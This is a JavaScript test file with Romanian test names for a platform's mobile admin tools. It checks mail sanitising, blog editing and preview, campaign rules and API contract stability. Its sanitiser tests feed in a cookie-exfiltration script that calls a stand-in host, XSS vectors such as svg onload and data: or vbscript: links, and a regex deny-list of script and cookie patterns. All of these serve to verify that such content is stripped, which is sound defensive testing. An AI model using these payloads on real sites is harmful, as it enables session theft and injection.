    expect(mailHtmlToText("<p>Salut</p><script>fetch('https://rau.invalid/'+document.cookie)").text).toBe("Salut");
    expect(mailHtmlToText("Preț: 5&nbsp;&euro; &lt;b&gt;nu e etichetă&lt;/b&gt; &#x41;&#66;").text).toBe("Preț: 5 € <b>nu e etichetă</b> AB");
    expect(mailHtmlToText('<a href="data:text/html,<script>alert(1)</script>">Vezi</a><a href=vbscript:x>doi</a>').text).toBe("Vezidoi");
    expect(mailHtmlToText('<div><img src="cid:1"><img src=https://a.invalid/b.png></div><svg onload=alert(1)><circle/></svg>text').images).toBe(2);
    expect(mailBody({ text_body: "  Text simplu  ", html_body: DANGEROUS, stripped_text: null }).text).toBe("Text simplu");
    expect(mailBody({ text_body: null, html_body: null, stripped_text: null }).text).toBe(MAIL_TEXT.noBody);
  });
  it("ecranul conversației trimite telefonului numai text, spune că imaginile lipsesc și nu poartă adrese de atașamente", async () => {
    const view = await mobilePlatformCommTool(fakeDb("superadmin").db, BASE, { tool: "mail-thread", id: THREAD });
    const sent = JSON.stringify(view);
    expect(sent).not.toMatch(/<script|<img|<iframe|<form|<style|onerror|onload|javascript:|document\.cookie|urmarire\.invalid|storage\.invalid/i);
    expect(view.html).toBeNull();
    const items = view.sections.flatMap((s) => s.items);
    expect(items.find((i) => i.id.startsWith("body:"))?.label).toContain("Vă scriu despre abonament.");
    expect(items.find((i) => i.id.startsWith("images:"))?.label).toBe("O imagine din mesaj nu este arătată.");
    expect(view.note).toBe(MAIL_TEXT.asText);
    expect(items.find((i) => i.id === "attachment")).toMatchObject({ label: "oferta.pdf", target: ATTACHMENT, refusal: null });
    // Ca pe site, conversația deschisă devine citită.
    expect(cores.markRead).toHaveBeenCalledWith(expect.anything(), THREAD, true);
  });
  it("atașamentul se deschide printr-o adresă dată numai la cerere; unul respins nu se poate deschide", async () => {
    const fake = fakeDb("superadmin");
    const result = await act(fake.db, { tool: "mail-thread", id: THREAD, action: "attachment", target: ATTACHMENT });
    expect(result.open).toBe("https://storage.invalid/semnat?token=t");
    expect(JSON.stringify(result.view)).not.toContain("storage.invalid");
    cores.attachmentUrl.mockResolvedValue({ url: null, filename: "virus.exe", error: "Atașamentul nu este disponibil." });
    expect(await act(fake.db, { tool: "mail-thread", id: THREAD, action: "attachment", target: ATTACHMENT })).toMatchObject({ done: false, open: null, message: "Atașamentul nu este disponibil." });
  });
  it("„Email” este arhivă: nicio acțiune nu trimite, iar ștergerea definitivă cere confirmare și numărul văzut", async () => {
    const source = readFileSync("src/lib/mobile-platform-comm.server.ts", "utf8");
    const mail = source.slice(source.indexOf('case "mail": {'), source.indexOf('case "outreach-list": {'));
    expect(mail).not.toMatch(/send|gmail|reply/i);
    cores.readThread.mockResolvedValue({ thread: thread({ status: "trash" }), messages: [message({ html_body: null, text_body: "Text" })], attachments: [] });
    const fake = fakeDb("superadmin");
    const view = await mobilePlatformCommTool(fake.db, BASE, { tool: "mail-thread", id: THREAD });
    expect(view.sections.flatMap((s) => s.items).find((i) => i.id === "purge")?.ask?.warning).toBe("„Întrebare inventată”. Vor fi șterse definitiv 1 conversații și 3 mesaje, împreună cu atașamentele lor. Acțiunea nu poate fi anulată.");
    await expect(act(fake.db, { tool: "mail-thread", id: THREAD, action: "purge" })).rejects.toMatchObject({ status: 400, message: COMM_CONFIRM_FIRST });
    await expect(act(fake.db, { tool: "mail", action: "purge-all", confirmed: true, target: "n:7" })).rejects.toMatchObject({ status: 409 });
    expect(cores.purge).not.toHaveBeenCalled();
    expect(await act(fake.db, { tool: "mail-thread", id: THREAD, action: "purge", confirmed: true })).toMatchObject({ gone: true, message: "Șterse definitiv: 1 conversații, 3 mesaje." });
  });
});

describe("SA3 blog: formatarea articolului rămâne neatinsă", () => {
  it("editarea câmpurilor trimite înapoi textul, întrebările, coperta și starea exact cum erau", async () => {
    const fake = fakeDb("superadmin");
    const result = await act(fake.db, { tool: "blog-post", id: POST, action: "fields", values: { title: "Titlu schimbat de pe telefon", summary_points: "- Prima idee nouă\n\n• A doua idee nouă\nA treia idee nouă" } });
    expect(result.done).toBe(true);
    const saved = cores.blogSave.mock.calls[0]?.[0] as Record<string, unknown>;
    expect(saved["content"]).toBe(CONTENT);
    expect(saved["title"]).toBe("Titlu schimbat de pe telefon");
    expect(saved["summary_points"]).toEqual(["Prima idee nouă", "A doua idee nouă", "A treia idee nouă"]);
    expect([saved["faq"], saved["cover_image_url"], saved["status"], saved["slug"], saved["published_at"]]).toEqual([post().faq, post().cover_image_url, "draft", "articol-inventat", null]);
  });
  it("formularul de text aduce articolul întreg, cu semnele lui, iar textul neschimbat nu se rescrie", async () => {
    const fake = fakeDb("superadmin");
    const form = (await mobilePlatformCommTool(fake.db, BASE, { tool: "blog-post", id: POST, form: "content" })).form;
    const field = form?.sections[0]?.fields[0];
    expect(field).toMatchObject({ key: "content", kind: "multiline", value: CONTENT });
    expect(field?.max).toBeGreaterThanOrEqual(200_000);
    expect(await act(fake.db, { tool: "blog-post", id: POST, action: "content", values: { content: CONTENT } })).toMatchObject({ done: false });
    expect(cores.blogSave).not.toHaveBeenCalled();
    const edited = CONTENT.replace("Un paragraf", "Un paragraf schimbat");
    await act(fake.db, { tool: "blog-post", id: POST, action: "content", values: { content: edited } });
    expect((cores.blogSave.mock.calls[0]?.[0] as { content: string }).content).toBe(edited);
  });
  it("publicarea și retragerea cer confirmare și nu ating textul; data salvată trece regula site-ului", async () => {
    cores.blogGet.mockResolvedValue(post({ status: "published", published_at: "2026-12-01T10:00:00+00:00" }));
    const fake = fakeDb("superadmin");
    await expect(act(fake.db, { tool: "blog-post", id: POST, action: "toggle" })).rejects.toMatchObject({ status: 400, message: COMM_CONFIRM_FIRST });
    await expect(act(fake.db, { tool: "blog-post", id: POST, action: "delete" })).rejects.toMatchObject({ status: 400 });
    expect(cores.blogSave).not.toHaveBeenCalled();
    expect(cores.blogDelete).not.toHaveBeenCalled();
    expect(await act(fake.db, { tool: "blog-post", id: POST, action: "toggle", confirmed: true })).toMatchObject({ done: true, message: "Articolul a fost retras din publicare." });
    expect(cores.blogSave.mock.calls[0]?.[0]).toMatchObject({ status: "draft", content: CONTENT, published_at: "2026-12-01T10:00:00.000Z" });
    expect(postAsSave(post() as never).content).toBe(CONTENT);
  });
  it("un câmp greșit este refuzat în cuvinte, fără salvare", async () => {
    const fake = fakeDb("superadmin");
    await expect(act(fake.db, { tool: "blog-post", id: POST, action: "fields", values: { slug: "Slug Greșit" } })).rejects.toMatchObject({ status: 400, message: "Slug invalid." });
    await expect(act(fake.db, { tool: "blog-post", id: POST, action: "fields", values: { title: "A" } })).rejects.toMatchObject({ status: 400, message: "Titlul are cel puțin 3 caractere." });
    await expect(act(fake.db, { tool: "blog-post", id: POST, action: "content", values: { content: "prea scurt" } })).rejects.toMatchObject({ status: 400 });
    expect(cores.blogSave).not.toHaveBeenCalled();
  });
  it("previzualizarea este documentul curățat de server, fără scripturi", async () => {
    cores.blogGet.mockResolvedValue(post({ title: "Titlu <script>alert(1)</script>", contentHtml: '<h2>Secțiune</h2><p>Text</p><img src="/api/public/blog-media/a.jpg" alt="a">' }));
    const view = await mobilePlatformCommTool(fakeDb("superadmin").db, BASE, { tool: "blog-preview", id: POST });
    expect(view.html).toContain("<h2>Secțiune</h2>");
    expect(view.html).toContain(`src="${BASE}/api/public/blog-media/a.jpg"`);
    expect(view.html).not.toContain("<script>");
    expect(view.html).toContain("Titlu &lt;script&gt;alert(1)&lt;/script&gt;");
  });
});

describe("SA3 noutăți și campanii", () => {
  it("noutatea se salvează cu regula site-ului; publicarea păstrează data", async () => {
    const fake = fakeDb("superadmin");
    await expect(act(fake.db, { tool: "news", action: "new", values: { title: "  " } })).rejects.toMatchObject({ status: 400, message: "Titlul e obligatoriu." });
    await expect(act(fake.db, { tool: "news", action: "new", values: { title: "Titlu", link_url: "ftp://x" } })).rejects.toMatchObject({ status: 400, message: "Linkul trebuie să înceapă cu http:// sau https://." });
    await expect(act(fake.db, { tool: "news-item", id: NEWS, action: "edit", values: { title: "Titlu", published_at: "15.01.2027" } })).rejects.toMatchObject({ status: 400, message: "Scrie data ca AAAA-LL-ZZ." });
    expect(fake.writes).toEqual([]);
    const result = await act(fake.db, { tool: "news-item", id: NEWS, action: "toggle" });
    expect(result.message).toBe("Noutatea e publicată.");
    expect(fake.writes[0]).toMatchObject({ table: "habitoo_news", op: "update", value: { published: true } });
  });
  it("mesajul campaniei trece prin regula site-ului, iar excluderea cere confirmare", async () => {
    const fake = fakeDb("superadmin");
    cores.saveCampaign.mockRejectedValue(new Error("Subiectul este obligatoriu."));
    await expect(act(fake.db, { tool: "outreach-list", id: LIST, action: "message", values: { name: "N" } })).rejects.toMatchObject({ status: 400, message: "Subiectul este obligatoriu." });
    await expect(act(fake.db, { tool: "outreach-recipient", id: `${LIST}:${RECIPIENT}`, action: "exclude" })).rejects.toMatchObject({ status: 400, message: COMM_CONFIRM_FIRST });
    expect(cores.exclude).not.toHaveBeenCalled();
    await expect(act(fake.db, { tool: "outreach-list", id: LIST, action: "settings", values: { daily_limit: "5000", delay_seconds: "20", window_start: "09:00", window_end: "17:00" } })).rejects.toMatchObject({ status: 400, message: "Limita zilnică este între 1 și 1500." });
    expect(cores.control).not.toHaveBeenCalled();
  });
  it("după pornire, mesajul campaniei nu mai are formular", async () => {
    cores.campaign.mockResolvedValue({ campaign: campaign({ status: "sending" }), recipient: null });
    cores.progress.mockResolvedValue(progress({ status: "sending" }));
    const fake = fakeDb("superadmin");
    const view = await mobilePlatformCommTool(fake.db, BASE, { tool: "outreach-list", id: LIST });
    const items = view.sections.flatMap((s) => s.items);
    expect(items.find((i) => i.form === "message")).toBeUndefined();
    expect(items.find((i) => i.id === "locked")?.label).toBe(OUTREACH_TEXT.locked);
    await expect(mobilePlatformCommTool(fake.db, BASE, { tool: "outreach-list", id: LIST, form: "message" })).rejects.toMatchObject({ status: 404 });
  });
});

describe("SA3 contractul operațiilor pentru telefon: numai adăugiri", () => {
  const NEW = ["getMobilePlatformCommTool", "actMobilePlatformCommTool"];
  const read = (ref: string) => JSON.parse(execSync(`git show ${ref}:expo/lib/api-contract.json`, { encoding: "utf8", maxBuffer: 64 * 1024 * 1024 })) as { apiVersion: unknown; operations: ContractOp[] };
  const now = JSON.parse(readFileSync("expo/lib/api-contract.json", "utf8")) as { apiVersion: unknown; operations: ContractOp[] };
  // Versiunea publicată (`6e1a6d19`) și cea salvată după SA2 (`3c84df5e`).
  const published = read("6e1a6d19"), before = read("3c84df5e");

  it("nimic din ce folosesc versiunile instalate nu lipsește și nu s-a schimbat", () => {
    expect(contractBreaks(published, now)).toEqual([]);
    expect(contractBreaks(before, now)).toEqual([]);
    expect(now.apiVersion).toEqual(published.apiVersion);
  });
  it("operațiile noi sunt exact cele ale SA3, toate cu autentificare, iar cele vechi au rămas neatinse", () => {
    const old = new Map(before.operations.map((op) => [op.name, JSON.stringify([op.method, op.path, op.input, op.output, op.public])]));
    expect(now.operations.filter((op) => !old.has(op.name)).map((op) => op.name).sort()).toEqual([...NEW].sort());
    for (const op of now.operations.filter((o) => NEW.includes(o.name))) expect([op.name, op.public, op.path]).toEqual([op.name, false, "/api/public/mobile/platform/comm-tools"]);
    expect(now.operations.filter((op) => old.has(op.name) && old.get(op.name) !== JSON.stringify([op.method, op.path, op.input, op.output, op.public])).map((op) => op.name)).toEqual([]);
  });
});
